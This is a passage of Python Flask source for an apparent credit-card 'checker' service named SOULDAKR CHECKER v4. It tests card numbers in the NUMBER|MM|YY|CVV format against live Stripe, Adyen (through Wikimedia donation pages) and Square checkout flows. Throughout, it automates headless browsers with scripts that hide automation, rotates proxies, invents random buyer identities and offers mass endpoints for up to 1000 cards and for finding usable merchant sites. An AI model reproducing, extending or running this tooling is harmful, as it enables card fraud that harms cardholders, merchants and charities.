                    setup_data = setup_response.json()
                except Exception:
                    setup_data = {'raw_response': setup_response.text}

                if setup_data.get('success', False):
                    data_status = setup_data['data'].get('status')
                    if data_status == 'requires_action':
                        return {"Response": "3D", "Status": "Declined"}
                    elif data_status == 'succeeded':
                        return {"Response": "Card Added", "Status": "Approved"}
                    elif 'error' in setup_data['data']:
                        error_msg = setup_data['data']['error'].get('message', 'Unknown error')
                        return {"Response": error_msg, "Status": "Declined"}

                if not setup_data.get('success') and 'data' in setup_data and 'error' in setup_data['data']:
                    error_msg = setup_data['data']['error'].get('message', 'Unknown error')
                    return {"Response": error_msg, "Status": "Declined"}

                if setup_data.get('status') in ['succeeded', 'success']:
                    return {"Response": "Card Added", "Status": "Approved"}
            except Exception as e:
                logger.error(f"Setup error: {e}")
                continue

    return {"Response": "All payment attempts failed", "Status": "Declined"}


# ==================== SITE TESTER ====================
def test_site_with_card(domain, proxy_dict):
    try:
        stripe_key = get_stripe_key(domain, proxy_dict)
        if not stripe_key:
            return {"domain": domain, "working": False, "status": "NO_STRIPE",
                    "response": "Site has no Stripe integration"}
        result = process_card_enhanced(domain, TEST_CARD, proxy_dict=proxy_dict)
        if result["Status"] == "Approved":
            return {"domain": domain, "working": True, "status": "LIVE", "response": result["Response"]}
        elif "insufficient" in result["Response"].lower():
            return {"domain": domain, "working": True, "status": "NO BALANCE", "response": result["Response"]}
        elif "3d" in result["Response"].lower() or "secure" in result["Response"].lower():
            return {"domain": domain, "working": True, "status": "3D", "response": result["Response"]}
        elif "declined" in result["Response"].lower():
            return {"domain": domain, "working": True, "status": "DECLINED", "response": result["Response"]}
        else:
            return {"domain": domain, "working": True, "status": "UNKNOWN", "response": result["Response"]}
    except Exception as e:
        return {"domain": domain, "working": False, "status": "DEAD", "response": str(e)}


# ==================== ADYEN / WIKIMEDIA ====================
def _parse_cc(cc: str):
    cc = (cc or "").strip()
    m = re.match(r'^(\d{13,19})\|(\d{1,2})\|(\d{2,4})\|(\d{3,4})$', cc)
    if not m:
        return None
    number, mm, yy, cvv = m.groups()
    if len(yy) == 4:
        yy = yy[2:]
    return number, mm.zfill(2), yy, cvv


def _classify_adyen(result_code: str, reason: str = ""):
    rc = (result_code or "").lower()
    reason_l = (reason or "").lower()
    if "authorised" in rc or "received" in rc or "authorised" in reason_l:
        return "CHARGED", f"Authorised ({reason or result_code})"
    if "refused" in rc or "declined" in rc or "refused" in reason_l or "not enough" in reason_l:
        return "DECLINED", f"Refused ({reason or result_code})"
    if "redirectshopper" in rc or "challengeshoper" in rc or "identifyshopper" in rc or "3d" in rc:
        return "APPROVED (3DS)", f"RedirectShopper ({reason or result_code})"
    if "error" in rc:
        return "DECLINED", f"Error ({reason or result_code})"
    return "UNKNOWN", f"{result_code or 'no result'} {reason}".strip()


def _adyen_run_sync(url: str, ccx: str, proxy_url=None):
    """Ejecuta la coroutine Adyen en un event loop aislado y devuelve SIEMPRE un dict."""
    result_holder = {}

    def _worker():
        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            try:
                result_holder["data"] = loop.run_until_complete(
                    _adyen_run_async(url, ccx, proxy_url)
                )
            finally:
                loop.close()
        except Exception as e:
            result_holder["data"] = {
                "status": "ERROR",
                "response": f"Adyen error: {e}",
                "resultCode": "",
                "reason": "",
                "redirectUrl": "",
                "thankyouUrl": ""
            }

    t = threading.Thread(target=_worker, daemon=True)
    t.start()
    t.join(timeout=150)

    data = result_holder.get("data")
    if not isinstance(data, dict):
        return {
            "status": "ERROR",
            "response": "Adyen timeout (150s) or invalid result",
            "resultCode": "",
            "reason": "",
            "redirectUrl": "",
            "thankyouUrl": ""
        }
    return data


async def _adyen_run_async(url: str, ccx: str, proxy_url=None):
    from playwright.async_api import async_playwright

    parsed = _parse_cc(ccx)
    if not parsed:
        return {
            "status": "DECLINED",
            "response": "Invalid card format. Use NUMBER|MM|YY|CVV",
            "resultCode": "",
            "reason": "invalid_card_format",
            "redirectUrl": "",
            "thankyouUrl": ""
        }

    number, mm, yy, cvv = parsed
    proxy_conf = _parse_proxy_for_playwright(proxy_url) if proxy_url else None
    launch_args = [
        "--disable-blink-features=AutomationControlled",
        "--no-sandbox",
        "--disable-dev-shm-usage",
        "--disable-gpu",
    ]

    async with async_playwright() as p:
        browser = await p.chromium.launch(
            headless=True,
            args=launch_args,
            proxy=proxy_conf if proxy_conf else None
        )
        context = await browser.new_context(
            user_agent=UserAgent().random,
            viewport={"width": 1280, "height": 900},
            locale="en-US",
            timezone_id="America/New_York",
            ignore_https_errors=True,
        )
        page = await context.new_page()
        adyen_result = {"resultCode": "", "reason": "", "redirectUrl": "", "thankyouUrl": ""}

        async def handle_response(resp):
            try:
                u = resp.url
                if "checkoutshopper" in u and ("/payments" in u or "/payments/details" in u):
                    body = await resp.text()
                    if "resultCode" in body:
                        m = re.search(r'"resultCode"\s*:\s*"([^"]+)"', body)
                        if m:
                            adyen_result["resultCode"] = m.group(1)
                        m2 = re.search(r'"refusalReason"\s*:\s*"([^"]+)"', body)
                        if m2:
                            adyen_result["reason"] = m2.group(1)
                        m3 = re.search(r'"redirectUrl"\s*:\s*"([^"]+)"', body)
                        if m3:
                            adyen_result["redirectUrl"] = m3.group(1)
            except Exception:
                pass

        page.on("response", lambda r: asyncio.create_task(handle_response(r)))

        try:
            await page.goto(url, wait_until="domcontentloaded", timeout=60000)
            await page.wait_for_timeout(3000)

            card_number_frame = None
            for _ in range(30):
                for fr in page.frames:
                    try:
                        name = (fr.name or "").lower()
                        furl = (fr.url or "").lower()
                        if "adyen" in name or "adyen" in furl or "securedfields" in furl or "checkoutshopper" in furl:
                            if await fr.query_selector("input[name='number'], input[data-fieldtype='encryptedCardNumber'], input[aria-label*='Card number']"):
                                card_number_frame = fr
                                break
                    except Exception:
                        continue
                if card_number_frame:
                    break
                await page.wait_for_timeout(500)

            if not card_number_frame:
                return {
                    "status": "ERROR",
                    "response": "No se encontró el iframe de tarjeta de Adyen",
                    "resultCode": "",
                    "reason": "no_adyen_iframe",
                    "redirectUrl": "",
                    "thankyouUrl": ""
                }

            num_sel = "input[name='number'], input[data-fieldtype='encryptedCardNumber'], input[aria-label*='Card number'], input[autocomplete='cc-number']"
            num_input = await card_number_frame.wait_for_selector(num_sel, timeout=15000)
            await num_input.click()
            await num_input.fill(number)

            exp_sel = "input[name='expiryDate'], input[data-fieldtype='encryptedExpiryDate'], input[aria-label*='Expiration'], input[placeholder*='MM'], input[autocomplete='cc-exp']"
            exp_input = await card_number_frame.wait_for_selector(exp_sel, timeout=10000)
            await exp_input.click()
            await exp_input.fill(f"{mm}/{yy}")

            cvv_sel = "input[name='cvc'], input[data-fieldtype='encryptedSecurityCode'], input[aria-label*='Security'], input[autocomplete='cc-csc']"
            cvv_input = await card_number_frame.wait_for_selector(cvv_sel, timeout=10000)
            await cvv_input.click()
            await cvv_input.fill(cvv)

            try:
                name_input = await card_number_frame.query_selector("input[name='holderName'], input[autocomplete='cc-name']")
                if name_input:
                    await name_input.fill("John Doe")
            except Exception:
                pass

            await page.wait_for_timeout(1500)

            donate_clicked = False
            for sel in [
                "button:has-text('Donate')",
                "button:has-text('Donar')",
                "button:has-text('Contribute')",
                "input[type='submit'][value*='Donate']",
                "button[type='submit']"
            ]:
                try:
                    btn = await page.wait_for_selector(sel, timeout=4000)
                    if btn:
                        await btn.click(force=True)
                        donate_clicked = True
                        break
                except Exception:
                    continue

            if not donate_clicked:
                return {
                    "status": "ERROR",
                    "response": "No se encontró el botón Donate",
                    "resultCode": "",
                    "reason": "no_donate_button",
                    "redirectUrl": "",
                    "thankyouUrl": ""
                }

            for _ in range(30):
                await page.wait_for_timeout(1000)
                cur_url = page.url
                if "thankyou.wikipedia.org" in cur_url or "thankyou" in cur_url:
                    adyen_result["thankyouUrl"] = cur_url
                    break
                if adyen_result["resultCode"]:
                    if adyen_result["redirectUrl"]:
                        await page.wait_for_timeout(1500)
                        if "thankyou" in page.url:
                            adyen_result["thankyouUrl"] = page.url
                            break
                        try:
                            await page.goto(adyen_result["redirectUrl"], wait_until="domcontentloaded", timeout=30000)
                            await page.wait_for_timeout(2000)
                            if "thankyou" in page.url:
                                adyen_result["thankyouUrl"] = page.url
                            break
                        except Exception:
                            break
                    break

            final_url = page.url
            if not adyen_result["thankyouUrl"] and "thankyou" in final_url:
                adyen_result["thankyouUrl"] = final_url

            page_text = ""
            if not adyen_result["resultCode"]:
                try:
                    page_text = await page.inner_text("body")
                except Exception:
                    page_text = ""

            rc = adyen_result["resultCode"]
            reason = adyen_result["reason"]
            if not rc and page_text:
                if "thank" in page_text.lower() and "donation" in page_text.lower():
                    rc = "Authorised"
                elif "refused" in page_text.lower() or "declined" in page_text.lower():
                    rc = "Refused"
                    m = re.search(r'(?i)(refused[^\.]{0,120}|declined[^\.]{0,120})', page_text)
                    if m:
                        reason = m.group(1)

            status, resp = _classify_adyen(rc, reason)
            return {
                "status": status,
                "response": resp,
                "resultCode": rc,
                "reason": reason,
                "redirectUrl": adyen_result["redirectUrl"],
                "thankyouUrl": adyen_result["thankyouUrl"]
            }

        except Exception as e:
            logger.error(f"[ady] exception: {e}")
            return {
                "status": "ERROR",
                "response": f"Adyen exception: {e}",
                "resultCode": adyen_result.get("resultCode", ""),
                "reason": adyen_result.get("reason", ""),
                "redirectUrl": adyen_result.get("redirectUrl", ""),
                "thankyouUrl": adyen_result.get("thankyouUrl", "")
            }
        finally:
            try:
                await browser.close()
            except Exception:
                pass


# ==================== SQUARE (PLAYWRIGHT FLOW) ====================
SQUARE_CLIENT_ID = "sq0idp-w46nJ_NCNDMSOywaCY0mwA"
SQUARE_SDK_VERSION = "1.83.14"

SQUARE_RESPONSE_MAP = {
    "APPROVED": "APPROVED", "AUTHORIZED": "APPROVED", "CAPTURED": "APPROVED",
    "SUCCESS": "APPROVED", "PAYMENT_SUCCESSFUL": "APPROVED",
    "GENERIC_DECLINE": "DECLINED", "INVALID_SECURITY_CODE": "CVV_MISMATCH",
    "CVV_MISMATCH": "CVV_MISMATCH", "INSUFFICIENT_FUNDS": "INSUFFICIENT_FUNDS",
    "DECLINE": "DECLINED", "DECLINED": "DECLINED",
    "3DS_REQUIRED": "3DS_REQUIRED", "AUTHENTICATION_REQUIRED": "3DS_REQUIRED",
}


def _sq_parse_url(url: str):
    m = re.search(r"merchant/([A-Z0-9]+)/checkout/([A-Z0-9]+)", url, re.IGNORECASE)
    if not m:
        raise ValueError("Could not parse Square URL")
    return m.group(1).upper(), m.group(2).upper()


def _sq_rand_zip():
    return random.choice(["10001","10019","10036","10065","10128","90024","90210","90401",
                          "90025","90067","60601","60611","60614","60637","60654","77002",
                          "77056","77007","77019","77027","85004","85016","85251","85254","85258"])


def _sq_rand_identity():
    firsts = ["james","john","robert","michael","william","david","richard","joseph",
              "thomas","charles","emma","olivia","ava","isabella","sophia","mia",
              "charlotte","amelia","harper","evelyn"]
    lasts = ["smith","johnson","williams","brown","jones","garcia","miller","davis",
             "wilson","taylor","anderson","thomas","jackson","white","harris","martin"]
    domains = ["gmail.com","yahoo.com","outlook.com","hotmail.com","icloud.com"]
    first = random.choice(firsts).capitalize()
    last = random.choice(lasts).capitalize()
    tag = "".join(random.choices(string.digits, k=random.randint(2, 5)))
    email = f"{first.lower()}{last.lower()}{tag}@{random.choice(domains)}"
    phone = f"{random.randint(200,999)}{random.randint(200,999)}{random.randint(1000,9999)}"
    return first, last, email, phone


def _sq_parse_response(data: Dict) -> Tuple[str, str]:
    if not data:
        return "UNKNOWN", "Empty response"
    errors = data.get("errors", [])
    if errors:
        error = errors[0]
        code = error.get("code", "UNKNOWN")
        detail = error.get("detail", error.get("message", "Unknown error"))
        if "GENERIC_DECLINE" in code or "DECLINE" in code:
            return "DECLINED", detail
        if "CVV" in code or "security" in detail.lower():
            return "CVV_MISMATCH", detail
        if "INSUFFICIENT" in code:
            return "INSUFFICIENT_FUNDS", detail
        if "3DS" in code or "authentication" in detail.lower():
            return "3DS_REQUIRED", detail
        return SQUARE_RESPONSE_MAP.get(code, code), detail
    payment = data.get("payment", {})
    if payment.get("id"):
        status = payment.get("status", "").upper()
        if status in ["COMPLETED", "APPROVED", "CAPTURED", "AUTHORIZED"]:
            return "APPROVED", f"Payment ID: {payment['id']}"
        elif status == "FAILED":
            cd = payment.get("card_details", {})
            errs = cd.get("errors", [])
            if errs:
                return "DECLINED", errs[0].get("detail", "Payment failed")
            return "DECLINED", f"Payment failed with status: {status}"
        return "UNKNOWN", f"Payment status: {status}"
    if data.get("status") == "SUCCESS":
        return "APPROVED", "Payment successful"
    if data.get("message"):
        msg = data.get("message", "")
        if "could not be found" in msg or "not found" in msg:
            return "SESSION_EXPIRED", "Checkout session expired or invalid"
        if "declined" in msg.lower():
            return "DECLINED", msg
    return "UNKNOWN", str(data)[:200]


async def _sq_get_card_nonce(checkout_url, cc, mes, ano, cvv, first, last, email, phone, zip_code, proxy=None):
    from playwright.async_api import async_playwright
    nonce = None
    error_msg = None

    async with async_playwright() as pw:
        launch_args = ["--disable-blink-features=AutomationControlled", "--no-sandbox", "--disable-gpu"]
        browser = await pw.chromium.launch(headless=True, args=launch_args)

        context_args = {
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                          "(KHTML, like Gecko) Chrome/136.0.7103.93 Safari/537.36",
            "viewport": {"width": 1366, "height": 768},
            "locale": "en-US",
            "timezone_id": "America/New_York",
        }

        if proxy:
            pw_proxy = _parse_proxy_for_playwright(proxy)
            if pw_proxy:
                context_args["proxy"] = pw_proxy
            else:
                await browser.close()
                return None, "invalid proxy for playwright"

        context = await browser.new_context(**context_args)
        page = await context.new_page()

        await page.add_init_script("""
            Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
            Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
            Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
            window.chrome = {runtime: {}};
        """)

        async def on_response(response):
            nonlocal nonce
            if "card-nonce" in response.url and response.status == 200:
                try:
                    data = await response.json()
                    if isinstance(data, dict) and data.get("card_nonce"):
                        nonce = data["card_nonce"]
                except Exception:
                    pass

        page.on("response", on_response)

        try:
            await page.goto(checkout_url, wait_until="networkidle", timeout=60000)
            await page.wait_for_timeout(4000)

            for sel in ['input[type="email"]', 'input[name="email"]', 'input[autocomplete="email"]']:
                try:
                    loc = page.locator(sel).first
                    if await loc.count() > 0 and await loc.is_visible(timeout=1000):
                        await loc.fill(email)
                        break
                except Exception:
                    pass

            for sel in ['input[type="tel"]', 'input[name="phone"]', 'input[autocomplete="tel"]']:
                try:
                    loc = page.locator(sel).first
                    if await loc.count() > 0 and await loc.is_visible(timeout=1000):
                        await loc.fill(phone)
                        break
                except Exception:
                    pass

            for sel in ['input[name="postalCode"]', 'input[autocomplete="postal-code"]', 'input[name="zip"]']:
                try:
                    loc = page.locator(sel).first
                    if await loc.count() > 0 and await loc.is_visible(timeout=1000):
                        await loc.fill(zip_code)
                        break
                except Exception:
                    pass

            try:
                await page.wait_for_selector('iframe[src*="squarecdn.com"]', state="attached", timeout=15000)
            except Exception:
                try:
                    await page.wait_for_selector(
                        'iframe[name*="card"], iframe[title*="card"], iframe[title*="payment"]',
                        state="attached", timeout=10000
                    )
                except Exception:
                    return None, "no square iframe found"

            outer = page.frame_locator('iframe[src*="squarecdn.com"]')

            for sel in ['input[autocomplete="cc-number"]', 'input[name="cardnumber"]',
                        'input[name="cardNumber"]', '#card-number']:
                try:
                    loc = outer.locator(sel).first
                    if await loc.count() > 0:
                        await loc.fill(cc)
                        break
                except Exception:
                    pass

            for sel in ['input[autocomplete="cc-exp"]', 'input[name="exp-date"]',
                        'input[name="expiration"]', '#expiration-date']:
                try:
                    loc = outer.locator(sel).first
                    if await loc.count() > 0:
                        await loc.fill(f"{mes}/{ano[-2:]}")
                        break
                except Exception:
                    pass

            for sel in ['input[autocomplete="cc-csc"]', 'input[name="cvc"]',
                        'input[name="cvv"]', '#cvv']:
                try:
                    loc = outer.locator(sel).first
                    if await loc.count() > 0:
                        await loc.fill(cvv)
                        break
                except Exception:
                    pass

            await page.wait_for_timeout(1000)

            for sel in ['button:has-text("Pay")', 'button:has-text("Complete")', 'button[type="submit"]']:
                try:
                    btn = page.locator(sel).first
                    if await btn.count() > 0 and await btn.is_visible(timeout=1000):
                        await btn.click(force=True)
                        break
                except Exception:
                    continue

            await page.wait_for_timeout(5000)

        except Exception as e:
            error_msg = f"{type(e).__name__}: {str(e)[:200]}"
        finally:
            await browser.close()

    return nonce, error_msg


def _sq_flow_sync(merchant_id, checkout_id, cc, mes, ano, cvv, amount=500, zip_code=None, proxy=None):
    """Envuelve el flujo async en un event loop aislado y devuelve SIEMPRE un dict."""
    holder = {}

    def _worker():
        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            try:
                holder["data"] = loop.run_until_complete(
                    _sq_flow_async(merchant_id, checkout_id, cc, mes, ano, cvv, amount, zip_code, proxy)
                )
            finally:
                loop.close()
        except Exception as e:
            holder["data"] = {"error": f"square flow exception: {e}", "proxy_dead": True}

    t = threading.Thread(target=_worker, daemon=True)
    t.start()
    t.join(timeout=180)

    data = holder.get("data")
    if not isinstance(data, dict):
        return {"error": "square timeout (180s) or invalid result", "proxy_dead": True}
    return data


async def _sq_flow_async(merchant_id, checkout_id, cc, mes, ano, cvv, amount=500, zip_code=None, proxy=None):
    import httpx

    first, last, email, phone = _sq_rand_identity()
    zip_code = zip_code or _sq_rand_zip()

    if not proxy:
        return {"error": "No proxy available for Square flow", "proxy_dead": False}

    checkout_url = f"https://checkout.square.site/merchant/{merchant_id}/checkout/{checkout_id}"
    nonce, pw_err = await _sq_get_card_nonce(
        checkout_url, cc, mes, ano, cvv,
        first, last, email, phone, zip_code, proxy=proxy
    )

    if not nonce:
        return {"error": f"Playwright nonce failed: {pw_err or 'no nonce'}",
                "step": 9, "proxy_dead": True}

    ua = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
          "(KHTML, like Gecko) Chrome/136.0.7103.93 Safari/537.36")
    ch = '"Not;A=Brand";v="8", "Chromium";v="136", "Google Chrome";v="136"'

    def _headers():
        return {
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "no-cache",
            "pragma": "no-cache",
            "priority": "u=1, i",
            "sec-ch-ua": ch,
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "user-agent": ua,
            "accept": "application/json, text/plain, */*",
            "content-type": "application/json",
            "origin": "https://checkout.square.site",
            "referer": checkout_url,
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
        }

    try:
        async with httpx.AsyncClient(timeout=30, proxy=proxy) as client:
            s1_url = f"https://checkout.square.site/api/merchant/{merchant_id}/checkout/{checkout_id}"
            s1_body = {
                "buyerControlledPrice": {"amount": amount, "currency": "USD", "precision": 2},
                "subscriptionPlanId": None,
                "oneTimePayment": True,
                "itemCustomizations": [],
            }

            r1 = await client.post(s1_url, headers=_headers(), json=s1_body)
            if r1.status_code != 200:
                return {"error": f"create order failed: {r1.status_code} {r1.text[:200]}",
                        "step": 1, "proxy_dead": True}

            order_data = r1.json()
            order_id = (order_data.get("order") or {}).get("id")
            location_id = (order_data.get("order") or {}).get("location_id", "")
            if not order_id:
                return {"error": "no order id", "step": 1, "proxy_dead": True}

            await client.patch(
                f"https://checkout.square.site/api/merchant/{merchant_id}/location/{location_id}/order/{order_id}",
                headers=_headers(), json=s1_body
            )
            await client.patch(
                f"https://checkout.square.site/api/merchant/{merchant_id}/location/{location_id}/order/{order_id}/visited",
                headers=_headers()
            )

            cust_body = {
                "given_name": first,
                "family_name": last,
                "email_address": email,
                "phone_number": {
                    "national_number": phone,
                    "region_code": "US",
                    "country_code": "1",
                    "formatted": ""
                },
                "shipping_address": {
                    "first_name": first,
                    "last_name": last,
                    "full_name": f"{first} {last}",
                    "phone": {
                        "national_number": phone,
                        "region_code": "US",
                        "country_code": "1",
                        "formatted": ""
                    },
                    "address_line_1": None,
                    "address_line_2": None,
                    "locality": None,
                    "administrative_district_level_1": None,
                    "postal_code": zip_code,
                    "country": "US",
                    "label": "Shipping",
                },
            }

            await client.patch(
                f"https://checkout.square.site/api/soc-platform/merchant/{merchant_id}"
                f"/location/{location_id}/order/{order_id}/customer",
                headers=_headers(), json=cust_body
            )

            s4_body = {
                "nonce": nonce,
                "buyer_postal_code": zip_code,
                "create_stored_payment_method": False,
                "country": "US",
            }

            r4 = await client.post(
                f"https://checkout.square.site/api/soc-platform/merchant/{merchant_id}"
                f"/location/{location_id}/order/{order_id}/checkout",
                headers=_headers(), json=s4_body
            )

            try:
                pay_data = r4.json()
            except Exception:
                pay_data = {"raw": r4.text[:500]}

            return {"status_code": r4.status_code, "data": pay_data}

    except Exception as e:
        return {"error": f"flow exception: {type(e).__name__}: {str(e)[:150]}",
                "step": 0, "proxy_dead": True}


def run_square_checkout(url: str, cc_param: str, amount_param: str = "5",
                         proxy_param: Optional[str] = None, zip_param: Optional[str] = None):
    """Endpoint helper: parsea y ejecuta el flow completo."""
    parts = cc_param.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "format: CC|MM|YY|CVV"}

    cc, mes, ano, cvv = [p.strip() for p in parts[:4]]
    if len(ano) == 2:
        ano = "20" + ano

    try:
        amt = float(amount_param)
        amount = int(amt * 100)
    except ValueError:
        amount = 500

    try:
        merchant_id, checkout_id = _sq_parse_url(url)
    except ValueError as e:
        return {"status": "ERROR", "message": str(e)}

    proxy_used = proxy_param or _pick_proxy()
    if not proxy_used:
        return {"status": "ERROR", "message": "No proxy available"}

    flow = _sq_flow_sync(
        merchant_id, checkout_id, cc, mes, ano, cvv,
        amount=amount, zip_code=zip_param, proxy=proxy_used
    )

    if flow.get("error"):
        return {
            "status": "ERROR",
            "message": flow["error"],
            "proxy_dead": flow.get("proxy_dead", False),
            "proxy": proxy_used
        }

    status, response = _sq_parse_response(flow.get("data", {}))
    return {
        "status": status,
        "response": response,
        "proxy": proxy_used,
        "raw": flow.get("data", {})
    }


# ==================== API ENDPOINTS ====================
def _valid_key(key):
    return key in ("souldakr_2026", "afuona_2026")


@app.route('/')
def home():
    return render_template_string(HTML_TEMPLATE)


@app.route('/process')
def process_request():
    try:
        key = request.args.get('key')
        domain = request.args.get('site')
        cc = request.args.get('cc')
        proxy_str = request.args.get('proxy')
        if not _valid_key(key):
            return jsonify({"error": "Invalid API key"}), 401
        if not domain:
            return jsonify({"error": "Missing domain"}), 400
        if not cc:
            return jsonify({"error": "Missing card"}), 400
        if not proxy_str:
            proxy_str = _pick_proxy()
            if not proxy_str:
                return jsonify({"error": "No proxies available in pool"}), 400
        domain = domain.replace('https://','').replace('http://','').split('/')[0]
        if not re.match(r'^\d{13,19}\|\d{1,2}\|\d{2,4}\|\d{3,4}$', cc):
            return jsonify({"error": "Invalid card format. Use: NUMBER|MM|YY|CVV"}), 400
        proxy_dict = parse_proxy_format(proxy_str)
        if not proxy_dict:
            return jsonify({"error": "Invalid proxy format"}), 400
        result = process_card_enhanced(domain, cc, proxy_dict=proxy_dict)
        _r = (result.get("Response") or "").lower()
        if any(w in _r for w in ["proxy","connection","timed out","timeout","ssl"]):
            _mark_dead(proxy_str, _r[:80])
        return jsonify({"Response": result.get("Response","Unknown"),
                        "Status": result.get("Status","Unknown")})
    except Exception as e:
        logger.error(f"Process request error: {e}")
        return jsonify({"error": str(e)}), 500


@app.route('/test_site')
def test_site_request():
    try:
        key = request.args.get('key')
        domain = request.args.get('site')
        proxy_str = request.args.get('proxy')
        if not _valid_key(key):
            return jsonify({"error": "Invalid API key"}), 401
        if not domain:
            return jsonify({"error": "Missing domain"}), 400
        if not proxy_str:
            proxy_str = _pick_proxy()
            if not proxy_str:
                return jsonify({"error": "No proxies available in pool"}), 400
        domain = domain.replace('https://','').replace('http://','').split('/')[0]
        proxy_dict = parse_proxy_format(proxy_str)
        if not proxy_dict:
            return jsonify({"error": "Invalid proxy format"}), 400
        return jsonify(test_site_with_card(domain, proxy_dict))
    except Exception as e:
        logger.error(f"Test site error: {e}")
        return jsonify({"error": str(e)}), 500


@app.route('/test_sites')
def test_sites_request():
    try:
        key = request.args.get('key')
        sites_param = request.args.get('sites')
        proxy_str = request.args.get('proxy')
        if not _valid_key(key):
            return jsonify({"error": "Invalid API key"}), 401
        if not sites_param:
            return jsonify({"error": "Missing sites"}), 400
        if not proxy_str:
            proxy_str = _pick_proxy()
            if not proxy_str:
                return jsonify({"error": "No proxies available in pool"}), 400
        domains = sites_param.split(',')[:50]
        proxy_dict = parse_proxy_format(proxy_str)
        if not proxy_dict:
            return jsonify({"error": "Invalid proxy format"}), 400
        results = []
        working_sites = []
        for domain in domains:
            domain = domain.strip()
            result = test_site_with_card(domain, proxy_dict)
            results.append(result)
            if result.get("working"):
                working_sites.append(result)
        selected = working_sites[0]["domain"] if working_sites else None
        return jsonify({
            "results": results, "selected": selected,
            "stats": {"total": len(results), "working": len(working_sites)}
        })
    except Exception as e:
        logger.error(f"Test sites error: {e}")
        return jsonify({"error": str(e)}), 500


@app.route('/mass')
def mass_request():
    try:
        key = request.args.get('key')
        domain = request.args.get('site')
        proxy_str = request.args.get('proxy')
        cards_param = request.args.get('cards')
        if not _valid_key(key):
            return jsonify({"error": "Invalid API key"}), 401
        if not domain:
            return jsonify({"error": "Missing domain"}), 400
        if not cards_param:
            return jsonify({"error": "Missing cards"}), 400
        if not proxy_str:
            proxy_str = _pick_proxy()
            if not proxy_str:
                return jsonify({"error": "No proxies available in pool"}), 400
        domain = domain.replace('https://','').replace('http://','').split('/')[0]
        cards = cards_param.split(',')[:1000]
        proxy_dict = parse_proxy_format(proxy_str)
        if not proxy_dict:
            return jsonify({"error": "Invalid proxy format"}), 400
        results = []
        approved = declined = threed = 0
        for card in cards:
            card = card.strip()
            result = process_card_enhanced(domain, card, proxy_dict=proxy_dict)
            if result.get("Status") == "Approved":
                approved += 1
            elif "3d" in result.get("Response","").lower() or "secure" in result.get("Response","").lower():
                threed += 1
            else:
                declined += 1
            results.append({
                "card": card,
                "response": result.get("Response","Unknown"),
                "status": result.get("Status","Unknown")
            })
        return jsonify({
            "results": results,
            "stats": {"total": len(results), "approved": approved,
                      "declined": declined, "threed": threed}
        })
    except Exception as e:
        logger.error(f"Mass request error: {e}")
        return jsonify({"error": str(e)}), 500


@app.route('/test_proxy')
def test_proxy_endpoint():
    proxy_str = request.args.get('proxy')
    if not proxy_str:
        return jsonify({"error": "Missing proxy parameter"}), 400
    proxy_dict = parse_proxy_format(proxy_str)
    if not proxy_dict:
        return jsonify({"error": "Invalid proxy format"}), 400
    is_working, result = test_proxy(proxy_dict)
    if is_working:
        return jsonify({"success": True, "ip": result, "proxy": proxy_str})
    else:
        return jsonify({"success": False, "error": f"Proxy test failed: {result}"}), 400


@app.route('/ady')
def ady_request():
    try:
        key = request.args.get('key')
        url = request.args.get('url')
        cc = request.args.get('cc')
        proxy_str = request.args.get('proxy')
        if not _valid_key(key):
            return jsonify({"error": "Invalid API key"}), 401
        if not url:
            return jsonify({"error": "Missing url"}), 400
        if not cc:
            return jsonify({"error": "Missing cc"}), 400
        proxy_used = proxy_str if proxy_str else _pick_proxy()
        result = _adyen_run_sync(url, cc, proxy_used)
        r_text = (result.get("response") or "").lower()
        if proxy_used and any(w in r_text for w in ["proxy","connection","timed out",
                                                       "timeout","net::err","ns_error"]):
            _mark_dead(proxy_used, r_text[:80])
        return jsonify({
            "status": result.get("status","UNKNOWN"),
            "response": result.get("response",""),
            "resultCode": result.get("resultCode",""),
            "reason": result.get("reason",""),
            "redirectUrl": result.get("redirectUrl",""),
            "thankyouUrl": result.get("thankyouUrl",""),
            "proxy": proxy_used or "DIRECT"
        })
    except Exception as e:
        logger.error(f"Adyen request error: {e}")
        return jsonify({"error": str(e)}), 500


@app.route('/square')
def square_request():
    try:
        key = request.args.get('key')
        url = request.args.get('url')
        cc = request.args.get('cc')
        amount = request.args.get('amount', '5')
        proxy_str = request.args.get('proxy')
        zip_code = request.args.get('zip')

        if not _valid_key(key):
            return jsonify({"status": "ERROR", "message": "Invalid API key"}), 401
        if not url:
            return jsonify({"status": "ERROR", "message": "Missing url"}), 400
        if not cc:
            return jsonify({"status": "ERROR", "message": "Missing cc"}), 400

        result = run_square_checkout(url, cc, amount_param=amount,
                                       proxy_param=proxy_str, zip_param=zip_code)
        if result.get("proxy_dead") and result.get("proxy"):
            _mark_dead(result["proxy"], result.get("message","")[:80])
        return jsonify({
            "status": result.get("status", "ERROR"),
            "response": result.get("response", result.get("message", "")),
            "proxy": result.get("proxy", proxy_str or "POOL"),
            "raw": result.get("raw", {})
        })
    except Exception as e:
        logger.error(f"Square request error: {e}")
        return jsonify({"status": "ERROR", "message": str(e)}), 500


@app.route('/health')
def health_check():
    return jsonify({"status": "healthy", "proxy_pool": len(_PROXY_POOL),
                    "dead": len(_DEAD_PROXIES)}), 200


@app.errorhandler(404)
def not_found(error):
    return jsonify({"error": "Endpoint not found"}), 404


@app.errorhandler(500)
def internal_error(error):
    return jsonify({"error": "Internal server error"}), 500


if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8000))
    print("🔥 SOULDAKR CHECKER v4 - Advanced Payment Gateway 🔥")
    print("=" * 60)
    print(f"🚀 Running on port: {port}")
    print(f"📱 Telegram: https://t.me/souldakr")
    print(f"👑 Developer: SOULDAKR")
    print(f"🔑 API Key: souldakr_2026")
    print(f"💳 Endpoints: /process /test_site /test_sites /mass /ady /square /test_proxy /health")
    print("=" * 60)
    app.run(host='127.0.0.1', port=port, debug=False)
